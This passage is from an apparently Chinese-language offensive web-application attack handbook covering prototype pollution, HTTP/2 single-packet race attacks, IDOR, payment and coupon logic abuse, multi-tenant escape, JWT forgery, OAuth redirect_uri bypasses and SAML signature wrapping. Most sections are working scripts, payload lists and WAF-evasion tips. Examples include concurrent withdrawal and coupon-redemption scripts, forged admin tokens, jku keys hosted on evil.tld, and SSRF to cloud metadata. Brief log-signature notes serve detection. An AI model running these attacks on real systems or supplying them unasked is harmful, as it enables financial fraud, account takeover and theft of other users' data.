| `transport_url` / `endpoint` | fetch/XHR URL | 数据外带 |

#### 12.3 确认脚本

```javascript
// 粘贴到 Console；先污染，再触发页面自身逻辑
Object.prototype.innerHTML = '<img src=x onerror=alert(document.domain)>';
Object.prototype.srcdoc   = '<script>alert(parent.document.domain)<\/script>';
// 触发：调用页面里某个渲染函数，或改 hash 让路由重绘
location.hash = '#/render';
// 读回确认
console.log({}.innerHTML);
```

**成功标志**：`alert` 弹出在目标域；`{}.innerHTML` 读回注入串；Network 面板出现外带请求。

**日志特征**：前端无日志；服务端只看得到含 `__proto__` 的 URL（若被采集）；CSP 报告 `script-src` 违规（若拦到）。

---

### 13. 检测 payload 与判读

**原理**：用"可观测副作用"而不是"是否报错"判断污染。三个稳定探针：状态码、JSON 缩进、响应头。

#### 13.1 探针矩阵

```bash
# 探针 1：状态码污染（影响所有 res.status 未显式赋值的路径）
curl -s -o /dev/null -w '%{http_code}\n' -X POST https://target.tld/api/merge \
  -H 'Content-Type: application/json' -d '{"__proto__":{"status":510}}'
curl -s -o /dev/null -w '%{http_code}\n' https://target.tld/

# 探针 2：JSON 缩进（express 的 app.set('json spaces') 从 prototype 兜底）
curl -s -X POST https://target.tld/api/merge -H 'Content-Type: application/json' \
  -d '{"__proto__":{"json spaces":8}}'
curl -s https://target.tld/api/echo

# 探针 3：响应头污染（cors / helmet 读 options 对象）
curl -s -D- -o /dev/null -X POST https://target.tld/api/merge -H 'Content-Type: application/json' \
  -d '{"__proto__":{"exposedHeaders":["X-Pwned"],"credentials":true}}' | grep -i x-pwned

# 探针 4：客户端属性可见性
curl -s 'https://target.tld/?__proto__[pwn]=1' | grep -c pwn
```

#### 13.2 判读表

| 现象 | 结论 | 下一步 |
| --- | --- | --- |
| 后续请求 200 → 510 | 服务端污染成功 | 转 11 章 RCE 链 |
| JSON 缩进变成 8 空格 | express 污染成功 | 试 `json spaces` + `status` 组合 |
| 响应头出现 `X-Pwned` | CORS 配置被污染 | 试 `origin: *` + `credentials: true` |
| 仅本地 JS 里 `{}.pwn` 有值 | 客户端污染成功 | 找 `innerHTML` gadget |
| 全部无变化 | 该入口有 `Object.create(null)` 兜底或键过滤 | 换 `constructor.prototype` 或换端点 |

**WAF 绕过要点**：`__proto__` 被规则拦时走 `constructor.prototype`；被 JSON schema 拦时用数组包裹；被解码两次时用 `%255f%255fproto%255f%255f`。

---

## 四、竞态条件

### 14. 单包多请求（HTTP/2 single-packet attack）

**原理**：HTTP/2 允许在同一 TCP 连接上并行多个 stream，且**多个帧可以塞进同一个 TCP 包**。服务端在一次读取里拿到 N 个完整请求，它们的处理窗口被压到微秒级，绕过"先查后写"的间隙。
James Kettle 2023 的原始结论：单包攻击把时间抖动从 ~4ms 降到 ~1ms，对 30 个并发仍能稳定命中。

#### 14.1 Turbo Intruder 脚本（Burp，single-packet）

```python
# Turbo Intruder: 单包攻击 —— 20 个并发请求在同一 TCP 段内发出
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2)     # BURP2 = HTTP/2 原生
    for i in range(20):
        engine.queue(target.req, gate='race1')
    engine.openGate('race1')                         # 一次性放行全部

def handleResponse(req, interesting):
    table.add(req)
```

#### 14.2 Turbo Intruder：last-byte sync（HTTP/1.1 版）

```python
# 先发 len-1 字节，再一次性发最后 1 字节 → 所有请求在同一时刻完成
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           requestsPerConnection=100,
                           pipeline=True)
    for i in range(30):
        engine.queue(target.req, gate='race1')

def handleResponse(req, interesting):
    table.add(req)
```
（Burp 内置 `Last-byte sync` 开关打上即可，脚本只负责排队。）

#### 14.3 raw socket 单包（不依赖 Burp）

```python
#!/usr/bin/env python3
# singlepacket.py — 30 个 HTTP/1.1 请求拼成一个 TCP 段，最后一次 write 全部放出
import socket, ssl, sys, time
HOST, PORT, PATH = sys.argv[1], int(sys.argv[2]), sys.argv[3]
N = 30
req = (b"POST %s HTTP/1.1\r\nHost: %s\r\nContent-Type: application/json\r\n"
       b"Content-Length: 34\r\n\r\n{\"coupon\":\"SAVE10\",\"qty\":1}        ") % (PATH.encode(), HOST.encode())
pad = b"X-Pad: " + b"A"*812 + b"\r\n"

ctx = ssl.create_default_context()
s = ctx.wrap_socket(socket.create_connection((HOST, PORT)), server_hostname=HOST)
batch = pad + req * N
s.sendall(batch[:-1])      # 少发最后 1 字节
time.sleep(0.15)           # 让服务端全部进入可执行状态
t0 = time.time()
s.sendall(batch[-1:])      # 单字节放行 → 所有请求同时到
out = b""
while True:
    d = s.recv(65535)
    if not d: break
    out += d
    if out.count(b"HTTP/1.1") >= N: break
print("elapsed", time.time()-t0, "responses", out.count(b"HTTP/1.1"))
print(out.count(b'"success":true'), "successes")
```

#### 14.4 直接打（curl 并行，精度差但能验证）

```bash
seq 30 | xargs -P30 -I{} curl -s -X POST https://target.tld/api/redeem \
  -H 'Content-Type: application/json' -H 'Cookie: session=XXX' \
  -d '{"coupon":"SAVE10"}' -o /tmp/r{}.json -w '%{http_code}\n'
grep -l 'redeemed' /tmp/r*.json | wc -l
```

**成功标志**：30 个并发里 >1 个返回成功（正常只该 1 个）；余额从 100 变 300；库存从 5 变 -25。

**日志特征**：同一毫秒内同一用户 20+ 请求；`Content-Length` 相同且 UA 相同；应用日志里"检查通过"出现 N 次但"扣减成功"只有 1 次（本该如此，出现 N 次即命中）。

---

### 15. 经典竞态场景

**原理**：所有"读-判断-写"三步不原子的地方都能打。钱包、库存、券、邀请、重置 token 是五类标配。

| 场景 | 不原子点 | 期望观测 | payload 关键字段 |
| --- | --- | --- | --- |
| 优惠券重复使用 | `SELECT used` → `UPDATE used=1` 之间 | 一券多用，余额翻 N 倍 | `{"coupon_code":"X"}` ×20 并发 |
| 提现 | `balance >= amount` 检查与扣减分离 | 余额扣一次、到账 N 次 | `{"amount":100,"to":"acct"}` ×20 |
| 库存扣减 | 库存读与减 | 超卖，库存负数 | `{"sku":"A","qty":1}` ×50 |
| 邀请奖励 | 奖励发放未幂等 | 一次邀请拿 N 份奖励 | `{"invite_code":"Y"}` ×20 |
| 密码重置 token 复用 | token 校验后未立刻作废 | 同一 token 改 N 个账号的密码 | 同 token 并发 `POST /reset` |
| 邮箱/手机验证 | 验证码校验与置位分离 | 一次验证码解绑多个 | `{"code":"123456"}` ×20 |
| 抽奖/秒杀 | 名额判断与写库分离 | 中奖数 > 库存 | ×100 并发 |
| 文件上传配额 | 已用空间检查与写入分离 | 突破配额 | 并发上传大文件 |
| 实名/风控审批 | 状态检查与置位分离 | 绕过人工审核 | 并发 `POST /approve` |

#### 15.1 提现竞态脚本

```python
import asyncio, aiohttp
URL = "https://target.tld/api/withdraw"
HDR = {"Cookie": "session=XXX", "Content-Type": "application/json"}

async def one(s, i):
    async with s.post(URL, json={"amount": 100, "to": "acct_1"}, headers=HDR) as r:
        return (i, r.status, await r.text())

async def main():
    conn = aiohttp.TCPConnector(limit=1)      # 单连接，靠 h2 多路复用
    async with aiohttp.ClientSession(connector=conn) as s:
        res = await asyncio.gather(*[one(s, i) for i in range(20)])
    print(sum(1 for _, c, t in res if c == 200 and "ok" in t), "success / 20")
    for r in res: print(r[0], r[1], r[2][:80])

asyncio.run(main())
```

**成功标志**：成功次数 > 1；账户余额只减一次而外部账户加 N 次；库存变负数。

**WAF 绕过**：给每个请求加不同 `X-Request-Id` 避免去重；错开 1ms 让"时间窗去重"失效；改 `Content-Type` 顺序让 body 哈希不同；轮换 `User-Agent`。

**日志特征**：同一 `session` 的 N 条请求时间戳差 <5ms；`INSERT` 语句在同一事务时间窗口重复；数据库死锁/唯一键冲突告警。

---

### 16. Race-The-Web 工具用法

**原理**：`race-the-web` 专做"单 packet / last-byte sync"两种模式，命令行输入原始请求即可，不需要 Burp。判据靠自动统计"成功标志字符串出现次数"。

#### 16.1 安装与跑

```bash
git clone https://github.com/TheHackersBrain/race-the-web.git && cd race-the-web
pip3 install -r requirements.txt

# 模式 1：single-packet（HTTP/2）
python3 race-the-web.py -u 'https://target.tld/api/redeem' -m POST \
  -H 'Cookie: session=XXX' -d '{"coupon":"SAVE10"}' -t 30 -sp

# 模式 2：last-byte sync（HTTP/1.1）
python3 race-the-web.py -u 'https://target.tld/api/withdraw' -m POST \
  -H 'Cookie: session=XXX' -H 'Content-Type: application/json' \
  -d '{"amount":100,"to":"acct_1"}' -t 20 -lb

# 模式 3：从 Burp 请求文件读（保留原始 CRLF）
python3 race-the-web.py -r req.txt -t 30 -sp
```

#### 16.2 判据

```bash
# 输出里关注三列
#   status   : 200 数量
#   matched  : 关键词命中数（用 -w 指定关键词）
#   timing   : 首末响应时间差，单 packet 应 <2ms
python3 race-the-web.py -u 'https://target.tld/api/redeem' -m POST \
  -H 'Cookie: session=XXX' -d '{"coupon":"SAVE10"}' -t 50 -sp -w '"success":true'
```

| 观测 | 结论 |
| --- | --- |
| `matched = 1`（50 并发） | 无竞态 |
| `matched ≥ 2` | 竞态成立，扩大并发找上限 |
| `timing spread > 20ms` | 不是真单包，退回 `-lb` 或减并发 |
| 出现 502/503 混合 200 | 服务端打崩了，降并发到 10 |

**成功标志**：`matched` 数 > 1 且能稳定复现三次；同一响应里 `balance` 出现多次扣减但回滚只一次。

**日志特征**：与 15 章相同；额外看 `timing spread` 与后端 `pool size` 的关系（连接池 1 → 强串行，无竞态）。

---

### 17. 限额绕过（TOCTOU）

**原理**：检查（check）与使用（use）之间的时间窗里换状态，让检查看到的旧值失效。与纯并发竞态的区别：TOCTOU 常需要**两次不同请求**，一个是"探针"，一个是"兑现"。

#### 17.1 上传配额

```bash
# 1) 先并发探测配额上限（记录 Content-Length 与 200/413 的临界）
for n in 1 2 5 10; do
  curl -s -o /dev/null -w "%{http_code} size=%{size_upload}\n" -X POST \
    https://target.tld/api/upload -H "Cookie: session=XXX" \
    -F "file=@big${n}.bin"
done

# 2) 在"检查已用空间"与"写入"之间插入并发写入（单 packet）
python3 - <<'EOF'
import asyncio, aiohttp, os
URL="https://target.tld/api/upload"; HDR={"Cookie":"session=XXX"}
async def up(s,i):
    data=aiohttp.FormData(); data.add_field('file', os.urandom(10*1024*1024), filename=f'f{i}.bin')
    async with s.post(URL,data=data,headers=HDR) as r: return r.status
async def main():
    conn=aiohttp.TCPConnector(limit=1)
    async with aiohttp.ClientSession(connector=conn) as s:
        print(await asyncio.gather(*[up(s,i) for i in range(20)]))
asyncio.run(main())
EOF
```

#### 17.2 审批/配额/次数类 TOCTOU

```
# 场景：一次审批只能过一个，用两个会话互相"卡窗"
会话 A：POST /api/approve  (请求被挂在待办，拖住 → 用 slow-write 让它 30s 不结束)
会话 B：POST /api/approve  (窗口内通过)
# slow-write 实现：
curl -s -X POST https://target.tld/api/approve -H 'Cookie: session=A' \
  -H 'Content-Length: 100' --data-binary '{"id":1}' --limit-rate 1
# 或直接 raw socket 发送头后不发送 body
```

#### 17.3 试用/次数限制

```bash
# 免费额度：把"重置额度"与"用掉额度"并发
seq 50 | xargs -P50 -I{} curl -s -X POST https://target.tld/api/use \
  -H 'Cookie: session=XXX' -d 'feature=pro' -o /dev/null -w '%{http_code}\n' | sort | uniq -c
```

**成功标志**：总上传量超配额；同一次审批通过两个不同 id；免费功能被调用 50 次仍返回 200。

**WAF 绕过**：`Content-Length` 用 chunked 规避体长检测；分块上传拆成多请求；`multipart` 边界随机化。

**日志特征**：`413` 与 `200` 混杂；同一配额计数键被并发自增；对象存储侧出现超出配额的 key。

---

## 五、逻辑漏洞与业务越权

### 18. 越权三型

**原理**：水平 = 同角色换对象（改 id）；垂直 = 低角色调高角色接口（改路径/改角色字段）；上下文 = 同角色同对象但跨了组织/租户边界。

| 类型 | 判定输入 | 典型入口 | 一句话验证 |
| --- | --- | --- | --- |
| 水平 IDOR | `id`/`uuid`/`order_no` | `/api/order/{id}` | 换成他人 id 仍 200 且含他人 PII |
| 垂直 | 路径/HTTP 方法/角色字段 | `/api/admin/*`、`PATCH /user {"role":"admin"}` | 低权账号直接调，返回业务数据而非 403 |
| 上下文 | `tenant_id`/`org_id`/子域 | `/api/t/{tenant}/docs` | 换 tenant 值仍返回他人数据 |

#### 18.1 批量探测（一次给全套）

```python
import requests
S = requests.Session(); S.cookies.set("session", "LOW_PRIV")
CASES = [
    ("GET",  "/api/admin/users",            None),
    ("GET",  "/api/user/1",                 None),   # 自己的是 /api/user/2
    ("GET",  "/api/user/1/orders",          None),
    ("POST", "/api/user/1/role",            {"role": "admin"}),
    ("GET",  "/api/t/other-tenant/docs",    None),
    ("GET",  "/api/internal/metrics",       None),
    ("PUT",  "/api/user/1",                 {"email": "x@evil.tld"}),
    ("GET",  "/api/v2/user/1",              None),   # 版本降级绕过
    ("GET",  "/api/user/1.json",            None),   # 后缀绕过
    ("GET",  "/api/user/1/",                None),   # 尾斜杠
]
for m, p, b in CASES:
    r = S.request(m, "https://target.tld"+p, json=b, allow_redirects=False)
    print(f"{m:4} {p:34} -> {r.status_code} {len(r.content):6}B {r.text[:60]!r}")
```

**成功标志**：低权会话拿到 200 + 他人数据；`PATCH role` 返回 200 且重新登录后是 admin；跨 tenant 请求返回他人文档。

**WAF 绕过**：`/api/admin` → `/api/Admin`、`/api/admin/`、`//api/admin`、`/api/./admin`、`/api/%61dmin`、`/api/admin;.json`、`/api/admin%00`、`X-Original-URL: /api/admin`、`X-Rewrite-URL`。

**日志特征**：同一用户短时间内遍历连续 id；403 与 200 交替；`X-Original-URL` 出现在访问日志；路径含 `..`/`;`/`%00`。

---

### 19. IDOR 的 12 个变体

**原理**：越权检测的失败多来自"只测了一条路径"。同一对象在 REST、GraphQL、导出、批量、嵌套、异步任务里各有独立鉴权实现，任意一条漏了就够。

```text
 1. 数字自增       /api/invoice/1001 → 1002
 2. UUID           /api/invoice/550e8400-...      （靠泄露源：邮件、导出、分享链接、JS 里的列表接口）
 3. 哈希/MD5       /api/file/5d41402abc4b2a76b9719d911017c592  （短哈希可爆破）
 4. 嵌套层级       /api/user/1/orders/2 → /api/user/1/orders/999（父对象校验、子对象不校验）
 5. 批量接口       POST /api/orders/batch {"ids":[1,2,3,4,5]} → 混入他人 id
 6. GraphQL        {"query":"{ user(id:1){ email phone } }"} / 别名批量 {a:user(id:1){email} b:user(id:2){email}}
 7. 导出接口       GET /api/export?ids=1,2,3 / GET /api/report.csv?user=2
 8. 异步任务       POST /api/job {"task_id":"..."} → GET /api/job/<他人 task_id>/result
 9. 文件/附件      GET /api/attachment?key=uploads/2/secret.pdf（对象存储直链，签名缺失）
10. 版本/环境      /api/v1/user/2 与 /api/v2/user/2 鉴权不一致；/api/internal/user/2
11. 参数污染       /api/user?id=2&id=1（后端取第一个，鉴权取最后一个）
12. 方法/形态变换  GET→POST/PUT/DELETE、JSON→form、加 .json/.xml 后缀、Accept: application/xml
```

#### 19.1 参数污染 + 形态变换测试

```bash
# 参数污染：不同层取不同值
curl -s 'https://target.tld/api/user?id=1&id=2' -H 'Cookie: session=XXX' | head -c 300
curl -s 'https://target.tld/api/user?id[]=2&id[]=1' -H 'Cookie: session=XXX' | head -c 300
curl -s 'https://target.tld/api/user?id=2%26id=1' -H 'Cookie: session=XXX' | head -c 300

# 形态变换（鉴权只挂在一处）
for m in GET POST PUT PATCH DELETE HEAD OPTIONS; do
  curl -s -o /dev/null -w "$m %{http_code}\n" -X $m 'https://target.tld/api/user/2' -H 'Cookie: session=XXX'
done
for s in '' '.json' '.xml' '/' ';.json' '%00'; do
  curl -s -o /dev/null -w "/api/user/2$s %{http_code}\n" "https://target.tld/api/user/2$s" -H 'Cookie: session=XXX'
done

# GraphQL 别名批量（一次请求读 100 个对象，绕过速率限制）
curl -s https://target.tld/graphql -H 'Content-Type: application/json' -H 'Cookie: session=XXX' \
  -d '{"query":"{a0:user(id:1){email} a1:user(id:2){email} a2:user(id:3){email} a3:user(id:4){email}}"}'
```

**成功标志**：任一形态返回他人数据；GraphQL 别名返回多条非本人 email；批量 id 混入时全部返回。

**WAF 绕过**：`?id=2` → `?id=2%00`（后端截断回 1）、`?id=2#1`、`?id=2%20`；GraphQL 用别名绕过基于 operation name 的规则；用 `POST` 的 `application/x-www-form-urlencoded` 绕过 JSON 规则。

**日志特征**：同一 token 顺序遍历 id；`OPTIONS`/`HEAD` 高频；GraphQL 单请求含大量别名；响应体大小随 id 变化（说明数据在返回）。

---

### 20. 支付逻辑

**原理**：金额与状态是两套信任链。金额篡改利用"前端算价、后端只校验签名字段"；状态机跳跃利用"只校验目标状态合法性、不校验迁移合法性"；退款重放利用"幂等键缺失"。

#### 20.1 金额篡改矩阵

```json
{"amount": -100, "currency": "CNY"}
{"amount": 0.01, "price": 999}
{"amount": 1e-2}
{"amount": "0.01"}
{"amount": 0.0100000001}
{"amount": 100, "amount": 0.01}
{"amount": [0.01]}
{"amount": {"$gt": 0}}
{"price": 0.01, "total": 999.99}
{"quantity": -1, "price": 100}
{"amount": 100, "currency": "JPY"}          # 换低面额币种，后端按数值比
{"amount": 100, "currency": "IDR"}
{"amount": 100.00, "discount": 200}
{"amount": 9999999999999999999}
{"amount": 0.1, "rate": 0.1, "fee": -0.01}
```

#### 20.2 状态机跳跃

```
正常：created → paid → shipped → delivered
试探：created → shipped（跳过 paid）
      created → refunded（未付款就退款）
      cancelled → paid（复活已取消订单）
      paid → paid（重复回调）
```

```bash
for st in paid shipped delivered refunded cancelled completed; do
  curl -s -X PATCH https://target.tld/api/order/1001/status \
    -H 'Cookie: session=XXX' -H 'Content-Type: application/json' \
    -d "{\"status\":\"$st\"}" -o /dev/null -w "$st %{http_code}\n"
done
```

#### 20.3 退款重放

```bash
# 同一退款回调连发（缺幂等键）
for i in $(seq 10); do
  curl -s -X POST https://target.tld/api/payment/refund -H 'Cookie: session=XXX' \
    -H 'Content-Type: application/json' -d '{"order":1001,"amount":99}' -o /dev/null -w '%{http_code} '
done; echo
# 改回调签名时间戳/交易号复用
curl -s -X POST https://target.tld/api/payment/notify \
  -H 'Content-Type: application/json' \
  -d '{"order":1001,"trade_no":"T123","status":"SUCCESS","sign":"<replay>"}'
```

**成功标志**：负数金额让余额增加；0.01 买到原价商品；跳过 paid 后能发货；同一订单到账多次退款。

**WAF 绕过**：金额用字符串 `" 1"`（前导空格）或 `1.0`；JSON 重复键；`Content-Type: text/plain` 传 JSON（部分框架仍解析）；用 `xml` 形态传 `<amount>`。

**日志特征**：订单状态从非相邻状态跳变；同一 `order` 出现多次 `refund success`；`amount` 为负或极小值；币种与账号所属地区不符。

---

### 21. 优惠券/积分/邀请：并发、叠加、跨账号

**原理**：券系统有三个独立缺陷面——并发（一张券多次核销）、叠加（互斥规则只在 UI 层）、跨账号（券与账号绑定只在领取时校验）。

#### 21.1 并发核销

```python
# 见 14.3 的 singlepacket.py，把 body 换成券核销
# 或 aiohttp 单连接 30 并发（15.1 模板复用）
```

#### 21.2 叠加与互斥绕过

```json
{"coupons": ["A", "B"]}                      # 期望一次一张
{"coupons": ["A", "A"]}                      # 同类重复
{"coupon": "A", "coupon": "B"}               # 重复键
{"code": "A,B"}
{"code": ["A", "B"]}
{"code": "A;B"}
{"code": "A B"}
{"code": "A\u0000B"}
{"coupon_id": 1, "coupon_ids": [1, 2, 3]}
{"voucher": "A", "referral": "B"}
```

#### 21.3 跨账号

```bash
# 券 A 在账号 1 领取，账号 2 使用（券未绑用户）
curl -s -X POST https://target.tld/api/cart/coupon -H 'Cookie: session=ACC2' \
  -H 'Content-Type: application/json' -d '{"code":"WELCOME-A"}'
# 积分转账给自己另一个号，负数或零
curl -s -X POST https://target.tld/api/points/transfer \
  -H 'Cookie: session=ACC1' -d '{"to":"ACC2","amount":-500}'
# 邀请奖励：自己邀请自己（邮箱变体 + 别名）
for e in "a@x.tld" "a+1@x.tld" "a+2@x.tld" "a.@x.tld" "A@x.tld" "a@X.TLD"; do
  curl -s -X POST https://target.tld/api/register -d "email=$e&invite=SELF" -o /dev/null -w "$e %{http_code}\n"
done
```

**成功标志**：一单用两张互斥券；券在未领取账号可用；负数额积分让目标账号加钱；同一邀请码在自己的多个别名邮箱上全部发放奖励。

**日志特征**：同一 `coupon_code` 短时间内多次 `redeem`；同一支付订单带多个 `discount` 记录；注册请求的邮箱局部部分相同、域名相同。

---

### 22. 多租户逃逸

**原理**：租户边界在应用层用参数表达（`tenant_id`、子域、JWT claim、header），一旦某接口信任了"客户端给的租户值"而没和自己会话里的租户比对，就穿透。

#### 22.1 六个入口

```
1. 路径参数      /api/t/{tenant}/...
2. Query         /api/docs?tenant=other
3. Header        X-Tenant-ID: other / X-Org-Id / X-Account
4. JWT claim     {"tenant":"other"}（签名有效但 claim 由客户端可控，如自签/弱签）
5. 子域          other.target.tld（Host 头伪造）
6. 请求体字段    {"tenant_id":"other","user_id":1}
```

#### 22.2 一次性打全

```bash
T=https://target.tld
H='Cookie: session=XXX'
curl -s -o /dev/null -w 'path   %{http_code}\n' "$T/api/t/other-tenant/docs" -H "$H"
curl -s -o /dev/null -w 'query  %{http_code}\n' "$T/api/docs?tenant=other-tenant" -H "$H"
curl -s -o /dev/null -w 'header %{http_code}\n' "$T/api/docs" -H "$H" -H 'X-Tenant-ID: other-tenant'
curl -s -o /dev/null -w 'host   %{http_code}\n' "$T/api/docs" -H "$H" -H 'Host: other-tenant.target.tld'
curl -s -o /dev/null -w 'body   %{http_code}\n' -X POST "$T/api/docs" -H "$H" \
  -H 'Content-Type: application/json' -d '{"tenant_id":"other-tenant"}'
# JWT 侧：解出 payload，改 tenant，再确认后端是否真的验签
python3 - <<'EOF'
import base64, json
t="<paste.jwt>"
h,p,s=t.split('.')
p+='='*(-len(p)%4)
print(json.dumps(json.loads(base64.urlsafe_b64decode(p)), indent=2))
EOF
```

#### 22.3 子域与 CORS 交叉

```bash
# 子域隔离靠 Host 判定时，用 Host 伪造
curl -s https://target.tld/api/me -H 'Host: acme.target.tld' -H 'Cookie: session=XXX'
# CORS 反射子域 → 从自己租户的子域读别人租户
curl -s -D- -o /dev/null https://target.tld/api/docs \
  -H 'Origin: https://evil.target.tld' | grep -i access-control
```

**成功标志**：跨租户路径返回 200 且 body 含他人组织名/员工邮箱；`X-Tenant-ID` 改值后数据跟着变；`Origin` 被反射且带 `Access-Control-Allow-Credentials: true`。

**WAF 绕过**：`X-Tenant-ID` 换成 `X-Tenant`/`Tenant-Id`/`x-tenant-id `（尾空格）；租户值用大小写变体 `Other-Tenant`；路径里 `%2e` 穿越到别的租户前缀。

**日志特征**：同一 `session` 的请求中 `tenant` 值频繁变化；`Host` 头与 `session` 所属租户不一致；CORS 预检请求 `Origin` 为外部域。

---

## 六、认证与会话

### 23. JWT 六种攻击

**原理**：JWT 的安全性完全落在"服务端如何选验签密钥与算法"。六种攻击对应六类实现缺陷：不验签、弱密钥、`kid` 可控、`jku`/`x5u` 可控、算法族混用。

#### 23.1 alg:none

```python
import base64, json
def b64(d): return base64.urlsafe_b64encode(json.dumps(d, separators=(',',':')).encode()).rstrip(b'=').decode()
h = {"alg":"none","typ":"JWT"}
p = {"sub":"admin","role":"admin","iat":1700000000}
print(b64(h)+"."+b64(p)+".")
# 变体：alg 大小写 None/nOnE；带空签名但保留尾部点；alg 换成 "None"
```

#### 23.2 弱密钥爆破

```bash
# 字典：rockyou + jwt-secrets
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt -a 0
# 或 john
john --format=HMAC-SHA256 --wordlist=rockyou.txt jwt.txt
# 拿到密钥后重签
python3 - <<'EOF'
import jwt
print(jwt.encode({"sub":"admin","role":"admin"}, "secret", algorithm="HS256"))
EOF
```

#### 23.3 kid 注入（四种）

```json
{"alg":"HS256","kid":"../../../../dev/null"}                 // 空密钥 → 用 "" 签
{"alg":"HS256","kid":"key1' UNION SELECT 'mysecret'--"}      // 若 kid 进 SQL
{"alg":"HS256","kid":"/etc/passwd"}                           // 若 kid 被当文件读
{"alg":"HS256","kid":"http://evil.tld/key"}                   // 若 kid 支持 URL
{"alg":"HS256","kid":"|id>/tmp/pwn"}                          // 若 kid 拼进 shell
```
`kid` 指向空文件时密钥为空串，签名用空串即可：
```python
import hmac, hashlib, base64
def b64(b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()
h=b64(b'{"alg":"HS256","typ":"JWT","kid":"/dev/null"}')
p=b64(b'{"sub":"admin"}')
sig=b64(hmac.new(b"", f"{h}.{p}".encode(), hashlib.sha256).digest())
print(f"{h}.{p}.{sig}")
```

#### 23.4 jku / x5u 劫持

```json
{"alg":"RS256","typ":"JWT","jku":"https://evil.tld/jwks.json"}
{"alg":"RS256","typ":"JWT","jku":"https://target.tld@evil.tld/jwks.json"}
{"alg":"RS256","typ":"JWT","x5u":"https://evil.tld/cert.pem"}
{"alg":"RS256","typ":"JWT","jwk":{"kty":"RSA","n":"...","e":"AQAB"}}   // 内嵌公钥
```
在 `evil.tld/jwks.json` 上放自己的公钥，用对应私钥签 `{"sub":"admin"}`。

#### 23.5 jku → SSRF

```json
{"jku":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}
{"jku":"http://127.0.0.1:8500/v1/agent/self"}
{"jku":"http://internal-admin:8080/jwks.json"}
```
服务端拉取 `jku` 时把内网响应当 JSON 解析，报错信息常带响应片段 → 读内部服务。

#### 23.6 算法混淆（RS256 → HS256）

```python
# 用服务端公开的 RSA 公钥（PEM）当 HMAC 密钥签 HS256
import jwt
pub = open("public.pem","rb").read()
tok = jwt.encode({"sub":"admin","role":"admin"}, pub, algorithm="HS256")
print(tok)
# 变体：公钥格式换 DER / PKCS#1 / 去掉换行；alg 写 hs256
```

**成功标志**：改 `role`/`sub` 后接口返回管理员数据；`alg:none` 的 token 被接受（200 而非 401）；用爆破出的密钥重签后 200。

**WAF 绕过**：JWT 放 `Authorization: Bearer` 与 `Cookie` 两处都试；`jku` 用 `https://evil.tld/jwks.json#`；payload 里加无关 claim 打乱规则特征；token 换 base64url 重编码。

**日志特征**：`alg` 值为 `none`/`None`/`HS256` 但密钥为 RSA；`kid` 含 `/`、`..`、`'`、`|`；`jku`/`x5u` 指向外部域；同一 `sub` 的 `iat` 异常。

---

### 24. OAuth / OIDC

**原理**：授权码流程的安全依赖三件事——`redirect_uri` 精确匹配、`state` 不可预测且绑定会话、`code` 一次性。任一处松，就能把别人的 code/token 拉到自己域。

#### 24.1 redirect_uri 六种绕过

```
1. 后缀追加       redirect_uri=https://target.tld/cb/../evil
                  redirect_uri=https://target.tld/cb%2f..%2fevil
2. 子域/前缀      redirect_uri=https://target.tld.evil.tld/cb
                  redirect_uri=https://evil.target.tld/cb
3. 参数注入       redirect_uri=https://target.tld/cb?next=https://evil.tld
                  redirect_uri=https://target.tld/cb#@evil.tld
4. 开放重定向链   redirect_uri=https://target.tld/redir?to=https://evil.tld
5. scheme/端口    redirect_uri=https://target.tld:443@evil.tld/cb
                  redirect_uri=https://target.tld:8443/cb    (端口不校验)
                  redirect_uri=http://target.tld/cb           (降级到 http)
6. 编码/双写      redirect_uri=https://target.tld/%2f%2fevil.tld
                  redirect_uri=https://target.tld/cb%00.evil.tld
                  redirect_uri=https://target.tld/cb\\evil.tld
                  redirect_uri=https://TARGET.tld/cb          (大小写)
```

#### 24.2 state 缺失 / 固定

```bash
# 不带 state 直接回调，看是否接受
curl -s -D- -o /dev/null "https://target.tld/callback?code=XXX"
# state 固定值复用（同一 state 用两次都成功 = 无绑定）
```

#### 24.3 PKCE 降级与 code 重用

```bash
# 授权请求里去掉 code_challenge（服务端若允许 = 降级）
https://idp/authorize?client_id=X&redirect_uri=...&response_type=code&scope=openid
# code 重用：同一 code 交两次，第二次仍发 token = 未一次性
curl -s -X POST https://idp/token -d "grant_type=authorization_code&code=CODE&redirect_uri=...&client_id=X"
curl -s -X POST https://idp/token -d "grant_type=authorization_code&code=CODE&redirect_uri=...&client_id=X"
```

#### 24.4 隐式流 token 泄露

```
https://idp/authorize?response_type=token&redirect_uri=https://target.tld/cb&client_id=X
→ Location: https://target.tld/cb#access_token=...&id_token=...
# 若 /cb 页面有第三方 JS（统计、客服），token 落在 fragment 后被脚本读出 → 外带
# 若 redirect_uri 可绕到 evil.tld，token 直落攻击者
```

#### 24.5 OIDC 侧

```json
{"id_token_hint":"<other user's id_token>"}
{"post_logout_redirect_uri":"https://evil.tld"}
{"prompt":"none","login_hint":"admin@target.tld"}     // 静默认证 + 邮箱枚举
```

**成功标志**：`Location` 跳到 `evil.tld` 且带 `code`/`token`；用别人的 code 换到自己会话；不带 `state` 的回调被接受。

**WAF 绕过**：`redirect_uri` 用双重编码 `%252f`；用 `#` 截断让后端只校验前半段；用 IDN 相似域 `targеt.tld`（西里尔 е）。

**日志特征**：`redirect_uri` 指向外部域；同一 `code` 两次 `/token` 请求；`state` 为空或重复；`scope` 含 `openid profile email offline_access` 且来源 IP 突变。

---

### 25. SAML：XSW 与解析差异

**原理**：SAML 响应是签名 XML。若签名只覆盖"第一个 `<Assertion>`"而业务读"最后一个/任意一个 `<Assertion>`"，攻击者塞入自己的未签名断言即可；XML 解析器的注释截断、命名空间混淆、重复 ID 让"签名处"与"读取处"错位。
XSW = XML Signature Wrapping：签名有效，被包装到了攻击者断言上。

#### 25.1 XSW 八种变体（结构示意）

```xml
<!-- 1. 签名断言保留，攻击断言插在其前 -->
<Response>
  <Assertion ID="evil"><Subject><NameID>admin</NameID></Subject></Assertion>
  <Assertion ID="orig"><ds:Signature>...valid...</ds:Signature><Subject><NameID>user</NameID></Subject></Assertion>
</Response>

<!-- 2. 攻击断言成为原断言子元素 -->
<Assertion ID="orig"><ds:Signature>...</ds:Signature>
  <Assertion ID="evil"><Subject><NameID>admin</NameID></Subject></Assertion>
</Assertion>

<!-- 3. 原断言塞进 <Extensions> / <Advice> -->
